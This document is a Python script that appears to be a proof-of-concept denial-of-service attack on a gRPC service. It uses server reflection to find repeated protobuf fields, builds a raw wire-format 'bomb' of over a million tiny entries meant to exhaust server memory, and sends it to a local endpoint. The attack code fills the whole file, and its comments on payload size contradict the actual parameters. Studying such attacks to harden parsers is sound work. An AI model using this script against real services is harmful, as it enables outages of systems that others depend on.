import grpc
from google.protobuf.internal import encoder
from grpc_reflection.v1alpha.proto_reflection_descriptor_database import ProtoReflectionDescriptorDatabase
from google.protobuf.descriptor_pool import DescriptorPool
import service_pb2
import service_pb2_grpc

def get_repeated_tags(channel):
    """Uses Reflection to find fields that are 'repeated' (Lists)."""
    db = ProtoReflectionDescriptorDatabase(channel)
    pool = DescriptorPool(db)
    desc = pool.FindMessageTypeByName('research.LogRequest')
    
    repeated_fields = []
    for field in desc.fields:
        if field.label == field.LABEL_REPEATED:
            repeated_fields.append((field.name, field.number))
    return repeated_fields

def encode_varint(value):
    """Encodes an integer as a Protobuf Varint."""
    bits = value & 0x7f
    value >>= 7
    res = bytearray()
    while value:
        res.append(0x80 | bits)
        bits = value & 0x7f
        value >>= 7
    res.append(bits)
    return res

def craft_bomb(tag, count, entry_size):
    """Creates a binary payload by manually constructing the wire format."""
    payload = bytearray()
    
    # Key = (tag << 3) | WireType(2)
    key = (tag << 3) | 2
    key_bytes = encode_varint(key)
    
    # The data we are repeating
    data = ("B" * entry_size).encode()
    len_bytes = encode_varint(len(data))
    
    # A single TLV (Tag-Length-Value) block
    single_entry = key_bytes + len_bytes + data
    
    print(f"[*] Manually generating bomb with {count} repetitions...")
    for _ in range(count):
        payload.extend(single_entry)
        
    return bytes(payload)

def run_research():
    addr = 'localhost:50051'
    with grpc.insecure_channel(addr) as channel:
        # 1. RECONNAISSANCE via Reflection
        print(f"[*] Querying Reflection on {addr}...")
        targets = get_repeated_tags(channel)
        print(f"[!] Found vulnerable repeated fields: {targets}")

        # 2. CRAFT THE BOMB
        # We send 20,000 entries of 100 bytes each
        # Wire size: ~2.1 MB | Memory expansion: ~50-100 MB
        tag_to_bomb = targets[0][1]
        raw_bomb = craft_bomb(tag=tag_to_bomb, count=1200000, entry_size=1)
        
        # 3. EXECUTE
        stub = service_pb2_grpc.BombServiceStub(channel)
        attack_msg = service_pb2.LogRequest()
        attack_msg.ParseFromString(raw_bomb)
        
        print(f"[*] Sending Bomb ({len(raw_bomb)/1024/1024:.2f} MB on wire)...")
        try:
            stub.SendLogs(attack_msg)
            print("[+] Attack successful. Check server RAM.")
        except Exception as e:
            print(f"[-] Server likely crashed: {e}")

if __name__ == '__main__':
    run_research()